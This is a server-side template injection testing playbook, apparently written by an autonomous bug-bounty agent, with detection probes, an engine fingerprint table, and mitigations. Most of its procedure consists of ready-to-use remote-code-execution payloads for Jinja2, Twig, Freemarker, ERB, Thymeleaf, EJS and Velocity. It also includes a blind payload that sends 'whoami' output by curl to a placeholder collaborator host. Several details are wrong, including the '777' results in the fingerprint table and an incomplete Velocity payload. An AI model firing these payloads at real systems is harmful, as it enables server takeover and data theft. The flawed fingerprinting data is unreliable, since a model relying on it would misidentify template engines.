# Server-Side Template Injection (SSTI) Testing

**Category:** Web Application
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: read-only test account, permission to scan with automated tools in non-production environments only.
- Legal note: [Reference to program's authorized testing policy]

## 2. Overview
Server-Side Template Injection occurs when user input is unsafely embedded into a template string and evaluated by the template engine. This allows attackers to inject template directives, leading to Remote Code Execution (RCE), file read, or Server-Side Request Forgery (SSRF) depending on the engine. Impact ranges from sensitive data disclosure to full server compromise. SSTI is most commonly found in scenarios where user names, email bodies, or rich-text content are rendered via templates.

## 3. Required Tools & Versions

| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| tplmap | latest | `pip install tplmap` | [GitHub](https://github.com/epinna/tplmap) |
| curl | v7.68+ | `apt install curl` | [curl.se](https://curl.se) |
| Burp Suite | 2023.1+ | Download from site | [PortSwigger](https://portswigger.net/burp) |

## 4. Step-by-Step Procedure

### 4.1 — Polyglot Detection Payload
Inject the following polyglot into every user-controlled parameter that might populate a template:

```
${{<%[%'"}}%\.
```

If the response reflects a modified, stripped, or error-containing version of this payload, SSTI is likely.

### 4.2 — Mathematical Probe
Inject arithmetic expressions for common engines:

```plaintext
{{7*7}}
${7*7}
#{7*7}
*{7*7}
{{7*'7'}}
<%= 7*7 %>
{{config}}
${7*7}
```

Expected result: `49` or `777` (string concatenation) in the response.

### 4.3 — Engine Fingerprinting
Use the following table to identify the engine:

| Expression | Likely Engine |
|------------|---------------|
| `{{7*7}}` = 49 | Jinja2, Twig, Nunjucks |
| `{{7*'7'}}` = 777 | Jinja2 |
| `${7*7}` = 49 | Freemarker, Velocity |
| `#{7*7}` = 49 | Velocity (older) |
| `*{7*7}` = 49 | Thymeleaf |
| `<%= 7*7 %>` = 49 | ERB (Ruby) |
| `{{7*7}}` = 777 | Mako (Python) |
| `<%= 7*7 %>` | EJS (Node.js) |

### 4.4 — RCE by Engine

**Jinja2 (Python):**
```plaintext
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

**Twig (PHP):**
```plaintext
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
```

**Freemarker (Java):**
```plaintext
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

**ERB (Ruby):**
```plaintext
<%= system("id") %>
```

**Thymeleaf (Java):**
```plaintext
${T(java.lang.Runtime).getRuntime().exec("id")}
```

**EJS (Node.js):**
```plaintext
<%= global.process.mainModule.require('child_process').execSync('id') %>
```

**Velocity (Java):**
```plaintext
#set($exec = $rt.getRuntime().exec("id"))
```

### 4.5 — Blind SSTI Detection
Use out-of-band (OOB) callbacks:

```plaintext
{{ ''.__class__.__mro__[1].__subclasses__()[X]('curl http://COLLABORATOR/$(whoami)') }}
```

1. Generate a Burp Collaborator or interactsh URL.
2. Inject the payload with the OOB URL.
3. Check for DNS / HTTP callback.

> **Tip:** Wrap expressions in `{% %}` blocks for Jinja2 when `{{ }}` is filtered. Always URL-encode special characters in HTTP requests.

## 5. Verification & Validation
- Confirm `49` appears in the response for `{{7*7}}`.
- For blind SSTI, verify the collaborator received an HTTP or DNS hit.
- For RCE, run `id` or `whoami` — redact output in report.

**Sample output (redacted):**
```
uid=1001(www-data) gid=1001(www-data) groups=1001(www-data)
```

## 6. Impact Assessment
- **CWE:** CWE-94 (Code Injection) / CWE-917 (Expression Language Injection)
- **CVSS v3.1:** 9.8 (Critical) — AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
- **Real-world consequences:** Full server takeover, data breach, lateral movement.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Sanitize user input before template rendering; disable `eval`-like template features.
- **Long-term:** Use logic-less templates (e.g., Mustache) or static site generation; never embed user data in template strings; sandbox template environments.

## 8. Rule Mapping

| Internal Rule ID | Description |
|------------------|-------------|
| Rule-7.3 | KILL WEAK FINDINGS — SSTI without RCE proof is informational only |

## 9. References
[^1]: OWASP SSTI — https://owasp.org/www-community/attacks/Server_Side_Template_Injection
[^2]: PortSwigger SSTI — https://portswigger.net/web-security/server-side-template-injection
[^3]: HackTricks SSTI — https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection
[^4]: tplmap — https://github.com/epinna/tplmap
